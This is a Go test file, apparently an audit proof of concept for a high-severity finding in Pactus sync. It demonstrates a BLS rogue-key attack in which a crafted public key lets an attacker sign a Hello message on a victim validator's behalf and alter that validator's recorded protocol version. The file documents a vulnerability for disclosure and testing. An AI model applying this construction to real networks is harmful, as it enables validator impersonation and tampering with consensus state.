package sync

// 发现编号：F-02（High）
// 漏洞点：Hello 聚合公钥缺少逐键持有证明。构造 P' = x·G2 - P_victim，使聚合公钥等于 x·G2，
//         用攻击者标量 x 签署 Hello 即可通过 BasicCheck，处理器随后写入 P_victim 地址的协议版本。
// 复现前提：Pactus 基线源码；本文件位于 sync 包；目标 validator 在合成委员会中，攻击者持有可用密钥对。
// 运行方式：将本文件复制到 Pactus 源码的 sync/ 目录，在源码根目录执行
//           go test -mod=readonly -run '^TestM3F02RogueKeyHelloUpdatesVictim$' -count=1 -timeout 60s -v ./sync
// 验证状态：2026-12-21 在 Go 1.27.5（windows/amd64）下通过。

import (
	"testing"

	bls12381 "github.com/consensys/gnark-crypto/ecc/bls12-381"
	lp2pnetwork "github.com/libp2p/go-libp2p/core/network"
	"github.com/pactus-project/pactus/crypto"
	"github.com/pactus-project/pactus/crypto/bls"
	"github.com/pactus-project/pactus/sync/bundle/message"
	"github.com/pactus-project/pactus/sync/peerset/peer/service"
	"github.com/pactus-project/pactus/types/protocol"
	"github.com/pactus-project/pactus/types/validator"
	"github.com/pactus-project/pactus/version"
	"github.com/stretchr/testify/require"
	"go.uber.org/mock/gomock"
)

func TestM3F02RogueKeyHelloUpdatesVictim(t *testing.T) {
	td := setup(t, nil)

	attackerKey := td.RandValKey()
	victimKey := td.RandValKey()
	td.state.FakeCommittee.FakeValidators = []*validator.Validator{
		validator.NewValidator(victimKey.PublicKey(), 0),
	}

	attackerPoint, err := attackerKey.PublicKey().PointG2()
	require.NoError(t, err)
	victimPoint, err := victimKey.PublicKey().PointG2()
	require.NoError(t, err)

	negVictim := new(bls12381.G2Affine)
	negVictim.Neg(victimPoint)

	rogueJac := new(bls12381.G2Jac)
	rogueJac.FromAffine(attackerPoint)
	rogueJac.AddMixed(negVictim)

	roguePoint := new(bls12381.G2Affine).FromJacobian(rogueJac)
	require.False(t, roguePoint.IsInfinity())

	rogueRaw := roguePoint.Bytes()
	rogueKey, err := bls.PublicKeyFromBytes(rogueRaw[:])
	require.NoError(t, err)

	pid := td.RandPeerID()
	msg := message.NewHelloMessage(
		pid,
		td.RandString(12),
		service.New(service.FullNode),
		td.state.LastBlockHeight(),
		td.state.LastBlockHash(),
		td.state.Genesis().Hash(),
	)
	msg.PublicKeys = []*bls.PublicKey{victimKey.PublicKey(), rogueKey}
	msg.Signature = attackerKey.Sign(msg.SignBytes())

	// 这一步是本 PoC 的核心：目标公钥在列表里，但聚合签名由攻击者标量 x 产生。
	require.NoError(t, msg.BasicCheck())

	td.connectPeer(pid, lp2pnetwork.DirInbound, false)

	victimAddress := victimKey.Address()
	updatedVictim := false
	updatedVersion := protocol.Version(0)

	td.state.EXPECT().
		UpdateValidatorProtocolVersion(gomock.Any(), gomock.Any()).
		Do(func(addr crypto.Address, version protocol.Version) {
			if addr == victimAddress {
				updatedVictim = true
				updatedVersion = version
			}
		}).
		Times(2)

	td.receivingNewMessage(td.sync, msg, pid)

	require.True(t, updatedVictim)
	require.Equal(t, version.NodeAgent.ProtocolVersion, updatedVersion)
}
